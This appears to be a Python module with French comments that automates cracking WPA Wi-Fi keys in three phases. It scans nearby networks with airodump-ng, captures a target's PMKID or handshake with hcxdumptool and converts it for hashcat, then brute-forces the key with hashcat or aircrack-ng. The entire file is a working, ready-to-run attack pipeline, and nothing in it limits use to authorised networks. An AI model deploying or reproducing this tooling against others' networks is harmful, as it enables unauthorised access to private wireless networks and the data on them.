"""Logique métier des trois phases : scan, capture, crack.

Chaque fonction est un « work » au sens de state.launch : elle journalise via
`state.log`, renvoie un dict de résultat, et lève une exception en cas d'échec
(la couche job la transforme alors en statut "error").
"""
import csv
import glob
import os
import re
import subprocess
import time

from . import config, system

_BSSID_RE = re.compile(r"^[0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5}$")


def _run_for(proc, seconds):
    """Laisse `proc` tourner `seconds`, puis l'arrête proprement (SIGTERM, puis kill)."""
    time.sleep(seconds)
    proc.terminate()
    try:
        proc.wait(timeout=5)
    except subprocess.TimeoutExpired:
        proc.kill()


def _clear(pattern):
    for f in glob.glob(pattern):
        os.remove(f)


def _parse_networks(csv_path):
    """Extrait les réseaux (bssid/channel/ssid) du CSV produit par airodump-ng."""
    networks = []
    with open(csv_path, newline="", encoding="utf-8", errors="ignore") as f:
        rows = list(csv.reader(f))
    for row in rows:
        if len(row) < 14:
            continue
        bssid = row[0].strip()
        if not _BSSID_RE.match(bssid):
            continue
        ssid = row[13].strip()
        if ssid:
            networks.append({"bssid": bssid, "channel": row[3].strip(), "ssid": ssid})
    return networks


def scan(state, phys_iface):
    """Passe en mode moniteur et écoute les réseaux alentour (SCAN_SECONDS)."""
    state.log(f"Passage de {phys_iface} en mode moniteur (arrêt des process concurrents)...")
    mon_iface = system.start_monitor(phys_iface)
    state.set_monitor(mon_iface, phys_iface)

    state.log(f"Mode moniteur actif : {mon_iface}. Scan {config.SCAN_SECONDS}s...")
    prefix = os.path.join(config.WORKDIR, "scan")
    _clear(prefix + "-*")

    proc = subprocess.Popen(
        ["airodump-ng", mon_iface, "--write", prefix, "--output-format", "csv"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    _run_for(proc, config.SCAN_SECONDS)

    csv_files = sorted(glob.glob(prefix + "-*.csv"))
    if not csv_files:
        raise RuntimeError("Aucun résultat de scan (réessaie).")

    networks = _parse_networks(csv_files[0])
    state.log(f"Scan terminé : {len(networks)} réseau(x) trouvé(s).")
    return {"networks": networks}


def capture(state, channel):
    """Capture passive du PMKID/handshake de la cible confirmée (CAPTURE_SECONDS)."""
    bssid, mon_iface = state.target()

    if channel:
        state.log(f"Réglage du canal {channel}...")
        system.set_channel(mon_iface, channel)

    cap_file = os.path.join(config.WORKDIR, "capture.pcapng")
    if os.path.exists(cap_file):
        os.remove(cap_file)

    state.log(
        f"Capture PMKID/handshake en cours ({config.CAPTURE_SECONDS}s, passif — pas de désauth)..."
    )
    proc = subprocess.Popen(
        ["hcxdumptool", "-i", mon_iface, "-o", cap_file,
         f"--filterlist_ap={bssid}", "--filtermode=2", "--enable_status=1"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    _run_for(proc, config.CAPTURE_SECONDS)

    if not os.path.exists(cap_file) or os.path.getsize(cap_file) == 0:
        raise RuntimeError("Aucune capture obtenue. Rapproche-toi de la box et réessaie.")

    hash_file = os.path.join(config.WORKDIR, "hash.22000")
    if os.path.exists(hash_file):
        os.remove(hash_file)
    system.run(["hcxpcapngtool", "-o", hash_file, cap_file])

    if not os.path.exists(hash_file) or os.path.getsize(hash_file) == 0:
        raise RuntimeError(
            "Pas de handshake/PMKID exploitable. Réessaie, ou attends qu'un appareil se (re)connecte."
        )

    state.log("Capture convertie au format hashcat avec succès.")
    return {"hash_file": hash_file, "cap_file": cap_file}


def crack(state, wordlist):
    """Tente de retrouver la clé via hashcat, avec repli sur aircrack-ng."""
    hash_file = os.path.join(config.WORKDIR, "hash.22000")

    if system.has_hashcat():
        state.log("Lancement de hashcat...")
        system.run(["hashcat", "-m", "22000", hash_file, wordlist, "--quiet"])
        shown = system.run(["hashcat", "-m", "22000", hash_file, "--show"]).stdout.strip()
        found = shown or None
    else:
        state.log("hashcat absent, fallback aircrack-ng...")
        cap_file = os.path.join(config.WORKDIR, "capture.pcapng")
        bssid, _ = state.target()
        found = system.run(["aircrack-ng", "-w", wordlist, "-b", bssid, cap_file]).stdout

    state.log("Cassage terminé.")
    return {"found": found}
